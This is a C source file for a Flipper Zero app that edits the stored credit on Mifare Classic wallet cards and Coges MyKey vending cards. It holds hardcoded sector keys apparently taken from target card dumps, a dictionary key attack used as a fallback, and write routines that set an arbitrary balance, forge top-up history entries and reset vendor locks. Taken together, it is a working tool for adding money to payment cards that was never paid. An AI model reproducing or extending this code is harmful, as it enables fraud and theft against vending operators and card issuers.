#include "nfc_credit_editor.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <dolphin/dolphin.h>
#include <nfc/protocols/iso14443_3a/iso14443_3a.h>
#include <nfc/protocols/iso14443_3a/iso14443_3a_poller_sync.h>
#include "key_cache.h"
#include "dict_attack.h"

// Poll interval while waiting for a card to be presented.
#define CARD_POLL_INTERVAL_MS 200

// ─── Candidate keys (KeyA) for the wallet value sector (sector 1) ─────────────
// The generic default key is tried first, then KeyA values observed on the
// target dumps. Add your own keys here if the card uses different ones.
static const MfClassicKey candidate_keys[] = {
    {{0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF}},
    {{0xFD, 0x6E, 0x5B, 0x89, 0xD7, 0x05}},
    {{0xD2, 0x41, 0x74, 0xA6, 0xF8, 0x2A}},
    {{0xF7, 0x64, 0x51, 0x83, 0xDD, 0x0F}},
    {{0xA0, 0xA1, 0xA2, 0xA3, 0xA4, 0xA5}},
    {{0xD9, 0x4A, 0x7F, 0xAD, 0xF3, 0x21}},
    {{0x24, 0xB7, 0x82, 0x50, 0x0E, 0xDC}},
};
#define CANDIDATE_KEY_COUNT (sizeof(candidate_keys) / sizeof(candidate_keys[0]))

// ─── Scene: Menu (choose card type) ──────────────────────────────────────────

static void menu_submenu_cb(void* ctx, uint32_t index) {
    App* app = ctx;
    view_dispatcher_send_custom_event(
        app->view_dispatcher, index == 0 ? AppEventMenuMifare : AppEventMenuCoges);
}

void scene_menu_on_enter(void* ctx) {
    App* app = ctx;
    submenu_reset(app->submenu);
    submenu_set_header(app->submenu, "Credit Editor - card type");
    submenu_add_item(app->submenu, "Mifare Classic wallet", 0, menu_submenu_cb, app);
    submenu_add_item(app->submenu, "Coges MyKey (ST25TB)", 1, menu_submenu_cb, app);
    view_dispatcher_switch_to_view(app->view_dispatcher, AppViewSubmenu);
}

bool scene_menu_on_event(void* ctx, SceneManagerEvent event) {
    App* app = ctx;
    if(event.type == SceneManagerEventTypeCustom) {
        if(event.event == AppEventMenuMifare) {
            app->card_type = CardMifare;
            scene_manager_next_scene(app->scene_manager, AppSceneReading);
            return true;
        }
        if(event.event == AppEventMenuCoges) {
            app->card_type = CardCoges;
            scene_manager_next_scene(app->scene_manager, AppSceneCogesMenu);
            return true;
        }
    }
    return false; // Back on the root menu exits the app
}

void scene_menu_on_exit(void* ctx) {
    App* app = ctx;
    submenu_reset(app->submenu);
}

// ─── Coges (ST25TB) helpers ──────────────────────────────────────────────────

// Decode the raw card read into app->coges and fill the displayed balances.
// Blocks past the card's capacity are filled with 0xFFFFFFFF so nothing reads
// outside St25tbData on smaller ST25TB variants.
static void coges_load_from_st25tb(App* app) {
    size_t num_blocks = st25tb_get_block_count(app->st25tb_data->type);
    for(int i = 0; i < COGES_BLOCK_COUNT; i++) {
        if(i < (int)num_blocks) {
            // Flipper stores blocks little-endian; mikai algorithm wants big-endian.
            app->coges.blocks[i] = __builtin_bswap32(app->st25tb_data->blocks[i]);
        } else {
            app->coges.blocks[i] = 0xFFFFFFFF;
        }
    }
    uint64_t uid = 0;
    for(int i = 0; i < 8; i++) {
        uid = (uid << 8) | app->st25tb_data->uid[i];
    }
    app->card_uid = uid;
    coges_init(&app->coges, app->coges.blocks, uid);
    app->current_balance  = coges_current_credit(&app->coges);
    app->previous_balance = coges_previous_credit(&app->coges);
}

typedef enum {
    ProbeNoCard, // nothing of this type in the field
    ProbeOk,     // detected and successfully decoded
    ProbeBad,    // detected but not usable (wrong keys / not a MyKey)
} CardProbe;

// Probe for an ST25TB / Coges MyKey. Fills app->coges on success.
static CardProbe probe_coges(App* app) {
    St25tbType type;
    if(st25tb_poller_sync_detect_type(app->nfc, &type) != St25tbErrorNone) {
        return ProbeNoCard;
    }
    // An ST25TB card is present — read it fully.
    if(st25tb_poller_sync_read(app->nfc, app->st25tb_data) != St25tbErrorNone) {
        return ProbeBad; // card detected but unreadable
    }
    if(st25tb_get_block_count(app->st25tb_data->type) < COGES_BLOCK_COUNT) {
        return ProbeBad; // too small for any Coges MyKey variant
    }
    coges_load_from_st25tb(app);
    if(coges_is_reset(&app->coges) || app->coges.blocks[COGES_B_OTP] == 0) {
        // Reset / uninitialised cards are only accepted by the Init flow.
        return app->do_reset ? ProbeOk : ProbeBad;
    }
    return ProbeOk;
}

// Read the card UID via ISO14443-3A anticollision (no keys needed). Returns the
// UID length, or 0 if no card answered.
static size_t read_mifare_uid(App* app, uint8_t* uid_out, size_t uid_out_max) {
    Iso14443_3aData* iso = iso14443_3a_alloc();
    size_t uid_len = 0;
    if(iso14443_3a_poller_sync_read(app->nfc, iso) == Iso14443_3aErrorNone) {
        const uint8_t* uid = iso14443_3a_get_uid(iso, &uid_len);
        if(uid && uid_len > 0) {
            if(uid_len > uid_out_max) uid_len = uid_out_max;
            memcpy(uid_out, uid, uid_len);
        } else {
            uid_len = 0;
        }
    }
    iso14443_3a_free(iso);
    return uid_len;
}

// Probe for a Mifare Classic wallet. Fills app->value_block/sector_key on success.
static CardProbe probe_mifare(App* app) {
    app->key_known = false;
    app->key_type  = MfClassicKeyTypeA;

    // Activate once to get the UID (anticollision needs no keys). A missing UID
    // means no ISO14443-A card is in the field yet — keep polling.
    uint8_t uid[10];
    size_t uid_len = read_mifare_uid(app, uid, sizeof(uid));
    if(uid_len == 0) return ProbeNoCard;

    // Build the ordered key list to try on the value sector:
    //   1. the sector key recovered by the stock reader (cache, by UID) — this is
    //      what makes per-UID diversified cards work without a static key list;
    //   2. the built-in candidate keys as a fallback.
    MfClassicKey keys[2 + CANDIDATE_KEY_COUNT];
    MfClassicKeyType types[2 + CANDIDATE_KEY_COUNT];
    size_t nkeys = 0;

    MfClassicKey cache_a, cache_b;
    bool has_a = false, has_b = false;
    if(key_cache_load_sector(VALUE_SECTOR, uid, uid_len, &cache_a, &has_a, &cache_b, &has_b)) {
        if(has_a) {
            keys[nkeys]  = cache_a;
            types[nkeys] = MfClassicKeyTypeA;
            nkeys++;
        }
        if(has_b) {
            keys[nkeys]  = cache_b;
            types[nkeys] = MfClassicKeyTypeB;
            nkeys++;
        }
    }
    for(size_t k = 0; k < CANDIDATE_KEY_COUNT; k++) {
        keys[nkeys]  = candidate_keys[k];
        types[nkeys] = MfClassicKeyTypeA;
        nkeys++;
    }

    // The card is present (we just read its UID), so try each key on block 4.
    for(size_t k = 0; k < nkeys && app->worker_running; k++) {
        MfClassicBlock tmp;
        if(mf_classic_poller_sync_read_block(app->nfc, VALUE_BLOCK_A, &keys[k], types[k], &tmp) ==
           MfClassicErrorNone) {
            app->sector_key     = keys[k];
            app->key_type       = types[k];
            app->key_known      = true;
            app->value_block[0] = tmp;
            break;
        }
    }

    // Last resort: full dictionary attack (user + system key files, the same
    // ones the stock NFC app's dictionary attack reads). Cache and our small
    // hardcoded list only cover keys we have already seen; the dictionary
    // covers the ~500-600 known default/manufacturer keys used across
    // countless Mifare Classic deployments. Slow (up to a couple of minutes),
    // so it only runs once the fast paths above have failed.
    if(!app->key_known) {
        MfClassicKey found;
        MfClassicBlock tmp;
        if(dict_attack_find_key(app->nfc, VALUE_BLOCK_A, &found) &&
           mf_classic_poller_sync_read_block(
               app->nfc, VALUE_BLOCK_A, &found, MfClassicKeyTypeA, &tmp) == MfClassicErrorNone) {
            app->sector_key     = found;
            app->key_type       = MfClassicKeyTypeA;
            app->key_known      = true;
            app->value_block[0] = tmp;
        }
    }

    if(!app->key_known) return ProbeBad; // card present but no key worked

    // Read the remaining two value blocks with the confirmed key.
    for(uint8_t i = 1; i < VALUE_BLOCK_COUNT; i++) {
        if(mf_classic_poller_sync_read_block(
               app->nfc, app_phys_block(i), &app->sector_key, app->key_type,
               &app->value_block[i]) != MfClassicErrorNone) {
            return ProbeBad;
        }
    }
    return ProbeOk;
}

// Protocol-specific read workers. The card type is chosen from the menu, so each
// worker runs a single poller only (no protocol switching / RF thrashing).

static int32_t mifare_read_worker(void* ctx) {
    App* app = ctx;
    CardProbe pm = ProbeNoCard;
    while(app->worker_running && (pm = probe_mifare(app)) == ProbeNoCard) {
        furi_delay_ms(CARD_POLL_INTERVAL_MS);
    }
    if(!app->worker_running) return 0;
    if(pm != ProbeOk) app->error_msg = "Unknown keys!\nCard uses keys\nnot in the list.";
    view_dispatcher_send_custom_event(
        app->view_dispatcher, pm == ProbeOk ? AppEventReadDone : AppEventKeysFailed);
    return 0;
}

static int32_t coges_read_worker(void* ctx) {
    App* app = ctx;
    CardProbe pc = ProbeNoCard;
    while(app->worker_running && (pc = probe_coges(app)) == ProbeNoCard) {
        furi_delay_ms(CARD_POLL_INTERVAL_MS);
    }
    if(!app->worker_running) return 0;
    if(pc != ProbeOk) app->error_msg = "Not a MyKey\nor unknown vendor.";
    view_dispatcher_send_custom_event(
        app->view_dispatcher, pc == ProbeOk ? AppEventReadDone : AppEventKeysFailed);
    return 0;
}

// ─── Scene: Reading ──────────────────────────────────────────────────────────

void scene_reading_on_enter(void* ctx) {
    App* app = ctx;
    popup_reset(app->popup);
    popup_set_header(app->popup,
                     app->card_type == CardCoges ? "Coges MyKey" : "Mifare wallet",
                     64, 8, AlignCenter, AlignTop);
    popup_set_text(
        app->popup,
        app->card_type == CardMifare ?
            "Hold card to the\nback of Flipper\n(may take a while on\nunknown keys)" :
            "Hold card to the\nback of Flipper",
        64, 38, AlignCenter, AlignCenter);
    view_dispatcher_switch_to_view(app->view_dispatcher, AppViewPopup);

    // LED activity indicator: blink blue continuously while scanning.
    notification_message(app->notifications, &sequence_blink_start_blue);

    app->worker_running = true;
    app->worker = furi_thread_alloc_ex(
        "nfc_read", 8192,
        app->card_type == CardCoges ? coges_read_worker : mifare_read_worker, app);
    furi_thread_start(app->worker);
}

bool scene_reading_on_event(void* ctx, SceneManagerEvent event) {
    App* app = ctx;
    if(event.type == SceneManagerEventTypeCustom) {
        if(event.event == AppEventReadDone) {
            if(app->card_type == CardMifare) {
                app_decode_value_blocks(app);
            } // Coges balances were already decoded in the worker
            dolphin_deed(DolphinDeedNfcReadSuccess);
            if(app->do_reset) {
                // Init flow: card read, now write the fresh image.
                scene_manager_next_scene(app->scene_manager, AppSceneWriting);
            } else {
                scene_manager_next_scene(app->scene_manager, AppSceneShowBalance);
            }
            return true;
        }
        if(event.event == AppEventReadFailed || event.event == AppEventKeysFailed) {
            // error_msg was set by the worker (specific to the failure)
            scene_manager_next_scene(app->scene_manager, AppSceneError);
            return true;
        }
    }
    // Back returns to the card-type menu (on_exit cancels and joins the worker).
    return false;
}

void scene_reading_on_exit(void* ctx) {
    App* app = ctx;
    notification_message(app->notifications, &sequence_blink_stop);
    app->worker_running = false;
    if(app->worker) {
        furi_thread_join(app->worker);
        furi_thread_free(app->worker);
        app->worker = NULL;
    }
}

// ─── Scene: ShowBalance ──────────────────────────────────────────────────────

static void show_balance_button_cb(GuiButtonType result, InputType type, void* context) {
    App* app = context;
    if(type == InputTypeShort) {
        view_dispatcher_send_custom_event(app->view_dispatcher, result);
    }
}

void scene_show_balance_on_enter(void* ctx) {
    App* app = ctx;
    widget_reset(app->widget);

    char buf[48];
    snprintf(buf, sizeof(buf), "%u.%02u EUR",
             app->current_balance / 100, app->current_balance % 100);
    widget_add_string_element(app->widget, 64, 4, AlignCenter, AlignTop,
                              FontPrimary, "Current balance");
    widget_add_string_element(app->widget, 64, 20, AlignCenter, AlignCenter,
                              FontPrimary, buf);

    // UID line (Coges only — the Mifare poller here doesn't keep it).
    bool has_uid = app->card_type == CardCoges && app->card_uid != 0;
    if(has_uid) {
        char uid_buf[24];
        snprintf(uid_buf, sizeof(uid_buf), "UID: %08lX%08lX",
                 (unsigned long)(app->card_uid >> 32),
                 (unsigned long)(app->card_uid & 0xFFFFFFFF));
        widget_add_string_element(app->widget, 64, 36, AlignCenter, AlignCenter,
                                  FontKeyboard, uid_buf);
    }

    char buf2[48];
    snprintf(buf2, sizeof(buf2), "Prev: %u.%02u EUR  Cnt: %u",
             app->previous_balance / 100, app->previous_balance % 100,
             app->current_counter);
    widget_add_string_element(app->widget, 64, has_uid ? 48 : 42, AlignCenter, AlignCenter,
                              FontSecondary, buf2);

    widget_add_button_element(app->widget, GuiButtonTypeLeft, "Back",
                              show_balance_button_cb, app);
    widget_add_button_element(app->widget, GuiButtonTypeRight, "Edit",
                              show_balance_button_cb, app);

    view_dispatcher_switch_to_view(app->view_dispatcher, AppViewWidget);
}

bool scene_show_balance_on_event(void* ctx, SceneManagerEvent event) {
    App* app = ctx;
    if(event.type == SceneManagerEventTypeCustom) {
        if(event.event == GuiButtonTypeRight) {
            scene_manager_next_scene(app->scene_manager, AppSceneInputCredit);
            return true;
        }
        if(event.event == GuiButtonTypeLeft) {
            scene_manager_search_and_switch_to_previous_scene(app->scene_manager,
                                                              AppSceneReading);
            return true;
        }
    }
    // Back → scan again.
    return false;
}

void scene_show_balance_on_exit(void* ctx) {
    App* app = ctx;
    widget_reset(app->widget);
}

// ─── Scene: InputCredit ──────────────────────────────────────────────────────

static bool credit_input_validator(const char* text, FuriString* error, void* ctx) {
    UNUSED(ctx);
    if(*text == '\0') {
        furi_string_set(error, "Enter a number");
        return false;
    }
    for(const char* p = text; *p; p++) {
        if(*p < '0' || *p > '9') {
            furi_string_set(error, "Digits only");
            return false;
        }
    }
    return true;
}

static void input_credit_callback(void* ctx) {
    App* app = ctx;
    view_dispatcher_send_custom_event(app->view_dispatcher, AppEventInputConfirmed);
}

void scene_input_credit_on_enter(void* ctx) {
    App* app = ctx;
    text_input_reset(app->text_input);
    text_input_set_header_text(app->text_input, "Balance in cents\n(2550 = 25.50 EUR)");
    // Pre-fill with the current balance (Init flow may want a fresh value).
    snprintf(app->input_buf, TEXT_INPUT_LEN, "%u", app->do_reset ? 0 : app->current_balance);
    text_input_set_result_callback(
        app->text_input,
        input_credit_callback,
        app,
        app->input_buf,
        TEXT_INPUT_LEN,
        false); // keep the pre-filled value, don't clear it
    text_input_set_validator(app->text_input, credit_input_validator, app);
    view_dispatcher_switch_to_view(app->view_dispatcher, AppViewTextInput);
}

bool scene_input_credit_on_event(void* ctx, SceneManagerEvent event) {
    App* app = ctx;
    if(event.type == SceneManagerEventTypeCustom && event.event == AppEventInputConfirmed) {
        uint32_t v = (uint32_t)atoi(app->input_buf);
        if(v > MAX_CREDIT_CENTS) {
            app->error_msg   = "Value too large!\nMax 9999 cents\n(= 99.99 EUR)";
            app->input_error = true;
            scene_manager_next_scene(app->scene_manager, AppSceneError);
        } else {
            app->new_balance = (uint16_t)v;
            // Init flow: the card has not been read yet, read it first.
            scene_manager_next_scene(app->scene_manager,
                                     app->do_reset ? AppSceneReading : AppSceneWriting);
        }
        return true;
    }
    return false;
}

void scene_input_credit_on_exit(void* ctx) {
    UNUSED(ctx);
}

// ─── NFC write worker (Mifare Classic) ───────────────────────────────────────

static int32_t write_worker_thread(void* ctx) {
    App* app = ctx;

    // Patch the in-memory value blocks with the new balance.
    app_patch_value_blocks(app, app->new_balance);

    // Wait for the card to be (re)presented and authenticate with the known key.
    while(app->worker_running) {
        MfClassicBlock tmp;
        if(mf_classic_poller_sync_read_block(
               app->nfc, VALUE_BLOCK_A, &app->sector_key, app->key_type, &tmp) ==
           MfClassicErrorNone) {
            break;
        }
        furi_delay_ms(CARD_POLL_INTERVAL_MS);
    }
    if(!app->worker_running) return 0; // cancelled

    // Write the three value blocks in one pass while the card is present.
    bool ok = true;
    app->write_total = VALUE_BLOCK_COUNT;
    for(uint8_t i = 0; i < VALUE_BLOCK_COUNT && app->worker_running; i++) {
        if(mf_classic_poller_sync_write_block(app->nfc, app_phys_block(i), &app->sector_key,
                                              app->key_type, &app->value_block[i]) !=
           MfClassicErrorNone) {
            ok = false;
            break;
        }
        app->write_progress = i + 1;
        view_dispatcher_send_custom_event(app->view_dispatcher, AppEventWriteProgress);
    }

    if(!ok) app->error_msg = "Write failed.\nRemove card and\ntry again.";
    view_dispatcher_send_custom_event(
        app->view_dispatcher, ok ? AppEventWriteDone : AppEventWriteFailed);
    return 0;
}

// ─── Coges (ST25TB) write worker ─────────────────────────────────────────────

static int32_t coges_write_worker_thread(void* ctx) {
    App* app = ctx;

    // Transaction date stamped into the history blocks: the Flipper RTC.
    DateTime dt;
    furi_hal_rtc_get_datetime(&dt);
    uint8_t day   = dt.day;
    uint8_t month = dt.month;
    uint8_t year  = (uint8_t)(dt.year - 2000); // MyKey stores a 2-digit year

    uint16_t cur_credit = coges_current_credit(&app->coges);

    CogesResult r;
    if(app->do_reset) {
        // DESTRUCTIVE: wipes vendor/key/history, then sets the new absolute credit.
        coges_reset(&app->coges);
        coges_set_generic_vendor(&app->coges);
        r = coges_set_cents(&app->coges, app->new_balance, day, month, year);
    } else if(app->new_balance > cur_credit) {
        // Top-up semantics: add the difference so the history keeps the old entry.
        r = coges_add_cents(&app->coges, app->new_balance - cur_credit, day, month, year);
    } else if(app->new_balance < cur_credit) {
        // Lowering the credit: the protocol has no "subtract", so rewrite absolute
        // (history is cleared, like a fresh charge).
        r = coges_set_cents(&app->coges, app->new_balance, day, month, year);
    } else {
        r = CogesOk; // same value, nothing to do
    }

    if(r != CogesOk) {
        app->error_msg = (r == CogesErrLocked) ? "Card has lock id:\ncannot charge."
                                               : "Card not chargeable\n(reset/no vendor).";
        view_dispatcher_send_custom_event(app->view_dispatcher, AppEventWriteFailed);
        return 0;
    }

    // Wait for the card to be (re)presented.
    while(app->worker_running) {
        uint32_t tmp;
        if(st25tb_poller_sync_read_block(app->nfc, COGES_B_CRED_A, &tmp) == St25tbErrorNone) {
            break;
        }
        furi_delay_ms(CARD_POLL_INTERVAL_MS);
    }
    if(!app->worker_running) return 0; // cancelled

    // Write only the EEPROM blocks that actually changed, from the operation
    // counter (0x12) up to the transaction pointer (0x3C). OTP / lock / system
    // blocks below 0x12 are never touched, so no counter wear and no tearing.
    bool ok = true;
    size_t num_blocks = st25tb_get_block_count(app->st25tb_data->type);
    app->write_progress = 0;
    app->write_total    = (uint8_t)(COGES_B_TXPTR - COGES_B_OPCTR + 1);

    for(int i = COGES_B_OPCTR; i <= COGES_B_TXPTR && app->worker_running; i++) {
        if(i >= (int)num_blocks) break; // card too small for this block
        uint32_t neu  = app->coges.blocks[i];
        uint32_t orig = __builtin_bswap32(app->st25tb_data->blocks[i]);
        if(neu == orig) continue; // unchanged — skip to save write cycles

        if(st25tb_poller_sync_write_block(app->nfc, i, __builtin_bswap32(neu)) !=
           St25tbErrorNone) {
            ok = false;
            break;
        }
        app->write_progress = (uint8_t)(i - COGES_B_OPCTR + 1);
        view_dispatcher_send_custom_event(app->view_dispatcher, AppEventWriteProgress);
    }

    // Verify the blocks that carry the credit and the history pointer.
    if(ok) {
        static const uint8_t verify_blocks[] = {COGES_B_CRED_A, COGES_B_CRED_B, COGES_B_TXPTR};
        for(size_t v = 0; v < sizeof(verify_blocks); v++) {
            uint32_t got = 0;
            uint32_t expected = __builtin_bswap32(app->coges.blocks[verify_blocks[v]]);
            if(st25tb_poller_sync_read_block(app->nfc, verify_blocks[v], &got) !=
                   St25tbErrorNone ||
               got != expected) {
                ok = false;
                app->error_msg = "Verification failed.\nBlock mismatch\nmay have occurred.";
                break;
            }
        }
    }

    if(!ok && !app->error_msg) app->error_msg = "Write failed.\nRemove card and\ntry again.";
    view_dispatcher_send_custom_event(
        app->view_dispatcher, ok ? AppEventWriteDone : AppEventWriteFailed);
    return 0;
}

// ─── Scene: Writing ──────────────────────────────────────────────────────────

void scene_writing_on_enter(void* ctx) {
    App* app = ctx;
    popup_reset(app->popup);
    popup_set_header(app->popup, "Writing...", 64, 8, AlignCenter, AlignTop);
    popup_set_text(app->popup, "Hold card still\nuntil done", 64, 38, AlignCenter, AlignCenter);
    view_dispatcher_switch_to_view(app->view_dispatcher, AppViewPopup);

    app->write_progress = 0;
    app->worker_running = true;
    app->worker = furi_thread_alloc_ex(
        "nfc_write", 8192,
        app->card_type == CardCoges ? coges_write_worker_thread : write_worker_thread, app);
    furi_thread_start(app->worker);
}

bool scene_writing_on_event(void* ctx, SceneManagerEvent event) {
    App* app = ctx;
    if(event.type == SceneManagerEventTypeCustom) {
        if(event.event == AppEventWriteProgress) {
            char buf[32];
            snprintf(buf, sizeof(buf), "Writing... %u/%u", app->write_progress,
                     app->write_total);
            popup_set_text(app->popup, buf, 64, 38, AlignCenter, AlignCenter);
            return true;
        }
        if(event.event == AppEventWriteDone) {
            notification_message(app->notifications, &sequence_success);
            dolphin_deed(DolphinDeedNfcSave);
            scene_manager_next_scene(app->scene_manager, AppSceneDone);
            return true;
        }
        if(event.event == AppEventWriteFailed) {
            scene_manager_next_scene(app->scene_manager, AppSceneError);
            return true;
        }
    }
    // Swallow Back during writing to avoid interrupting mid-write.
    if(event.type == SceneManagerEventTypeBack) {
        return true;
    }
    return false;
}

void scene_writing_on_exit(void* ctx) {
    App* app = ctx;
    app->worker_running = false;
    if(app->worker) {
        furi_thread_join(app->worker);
        furi_thread_free(app->worker);
        app->worker = NULL;
    }
}

// ─── Scene: Done ─────────────────────────────────────────────────────────────

static void done_button_cb(GuiButtonType result, InputType type, void* context) {
    App* app = context;
    if(type == InputTypeShort) {
        view_dispatcher_send_custom_event(app->view_dispatcher, result);
    }
}

void scene_done_on_enter(void* ctx) {
    App* app = ctx;
    widget_reset(app->widget);

    char buf[48];
    snprintf(buf, sizeof(buf), "%u.%02u EUR", app->new_balance / 100, app->new_balance % 100);
    widget_add_string_element(app->widget, 64, 8, AlignCenter, AlignTop, FontPrimary, "Done!");
    widget_add_string_element(app->widget, 64, 28, AlignCenter, AlignCenter, FontPrimary, buf);
    widget_add_button_element(app->widget, GuiButtonTypeLeft, "Re-edit", done_button_cb, app);
    widget_add_button_element(app->widget, GuiButtonTypeRight, "Scan", done_button_cb, app);
    view_dispatcher_switch_to_view(app->view_dispatcher, AppViewWidget);
}

bool scene_done_on_event(void* ctx, SceneManagerEvent event) {
    App* app = ctx;
    if(event.type == SceneManagerEventTypeCustom) {
        if(event.event == GuiButtonTypeLeft) {
            scene_manager_search_and_switch_to_previous_scene(app->scene_manager,
                                                              AppSceneInputCredit);
            return true;
        }
        if(event.event == GuiButtonTypeRight) {
            scene_manager_search_and_switch_to_previous_scene(app->scene_manager,
                                                              AppSceneReading);
            return true;
        }
    }
    if(event.type == SceneManagerEventTypeBack) {
        scene_manager_search_and_switch_to_previous_scene(app->scene_manager, AppSceneReading);
        return true;
    }
    return false;
}

void scene_done_on_exit(void* ctx) {
    App* app = ctx;
    widget_reset(app->widget);
}

// ─── Scene: Error ────────────────────────────────────────────────────────────

static void error_popup_cb(void* ctx) {
    App* app = ctx;
    view_dispatcher_send_custom_event(app->view_dispatcher, AppEventPopupBack);
}

void scene_error_on_enter(void* ctx) {
    App* app = ctx;
    popup_reset(app->popup);
    popup_set_header(app->popup, "Error", 64, 8, AlignCenter, AlignTop);
    popup_set_text(app->popup,
                   app->error_msg ? app->error_msg : "Unknown error",
                   64, 38, AlignCenter, AlignCenter);
    popup_set_context(app->popup, app);
    popup_set_callback(app->popup, error_popup_cb);
    view_dispatcher_switch_to_view(app->view_dispatcher, AppViewPopup);
}

bool scene_error_on_event(void* ctx, SceneManagerEvent event) {
    App* app = ctx;
    bool dismiss = (event.type == SceneManagerEventTypeBack) ||
                   (event.type == SceneManagerEventTypeCustom && event.event == AppEventPopupBack);
    if(dismiss) {
        if(app->input_error) {
            // Input validation error — go back to InputCredit to fix the value.
            app->input_error = false;
            scene_manager_search_and_switch_to_previous_scene(app->scene_manager,
                                                              AppSceneInputCredit);
        } else {
            // Other errors — go back to Reading to scan again.
            scene_manager_search_and_switch_to_previous_scene(app->scene_manager,
                                                              AppSceneReading);
        }
        return true;
    }
    return false;
}

void scene_error_on_exit(void* ctx) {
    App* app = ctx;
    popup_set_callback(app->popup, NULL);
    popup_reset(app->popup);
}

// ─── Scene: CogesMenu (Edit credit / Init new card) ──────────────────────────

static void coges_menu_cb(void* ctx, uint32_t index) {
    App* app = ctx;
    view_dispatcher_send_custom_event(
        app->view_dispatcher, index == 0 ? AppEventCogesEdit : AppEventCogesInit);
}

void scene_coges_menu_on_enter(void* ctx) {
    App* app = ctx;
    submenu_reset(app->submenu);
    submenu_set_header(app->submenu, "Coges MyKey");
    submenu_add_item(app->submenu, "Edit credit", 0, coges_menu_cb, app);
    submenu_add_item(app->submenu, "Init new card", 1, coges_menu_cb, app);
    view_dispatcher_switch_to_view(app->view_dispatcher, AppViewSubmenu);
}

bool scene_coges_menu_on_event(void* ctx, SceneManagerEvent event) {
    App* app = ctx;
    if(event.type == SceneManagerEventTypeCustom) {
        if(event.event == AppEventCogesEdit) {
            app->do_reset = false;
            scene_manager_next_scene(app->scene_manager, AppSceneReading);
            return true;
        }
        if(event.event == AppEventCogesInit) {
            scene_manager_next_scene(app->scene_manager, AppSceneConfirmReset);
            return true;
        }
    }
    return false;
}

void scene_coges_menu_on_exit(void* ctx) {
    App* app = ctx;
    submenu_reset(app->submenu);
}

// ─── Scene: ConfirmReset ─────────────────────────────────────────────────────

static void confirm_reset_button_cb(GuiButtonType result, InputType type, void* context) {
    App* app = context;
    if(type == InputTypeShort) {
        view_dispatcher_send_custom_event(app->view_dispatcher, result);
    }
}

void scene_confirm_reset_on_enter(void* ctx) {
    App* app = ctx;
    widget_reset(app->widget);
    widget_add_string_element(app->widget, 64, 6, AlignCenter, AlignTop,
                              FontPrimary, "Factory reset?");
    widget_add_string_element(app->widget, 64, 28, AlignCenter, AlignCenter, FontSecondary,
                              "Resets vendor, key\nand history.\nNew credit required.");
    widget_add_button_element(app->widget, GuiButtonTypeLeft, "No", confirm_reset_button_cb, app);
    widget_add_button_element(app->widget, GuiButtonTypeRight, "Yes", confirm_reset_button_cb, app);
    view_dispatcher_switch_to_view(app->view_dispatcher, AppViewWidget);
}

bool scene_confirm_reset_on_event(void* ctx, SceneManagerEvent event) {
    App* app = ctx;
    if(event.type == SceneManagerEventTypeCustom) {
        if(event.event == GuiButtonTypeRight) {
            app->do_reset = true;
            scene_manager_next_scene(app->scene_manager, AppSceneInputCredit);
            return true;
        }
        if(event.event == GuiButtonTypeLeft) {
            scene_manager_search_and_switch_to_previous_scene(app->scene_manager,
                                                              AppSceneCogesMenu);
            return true;
        }
    }
    if(event.type == SceneManagerEventTypeBack) {
        scene_manager_search_and_switch_to_previous_scene(app->scene_manager,
                                                          AppSceneCogesMenu);
        return true;
    }
    return false;
}

void scene_confirm_reset_on_exit(void* ctx) {
    App* app = ctx;
    widget_reset(app->widget);
}
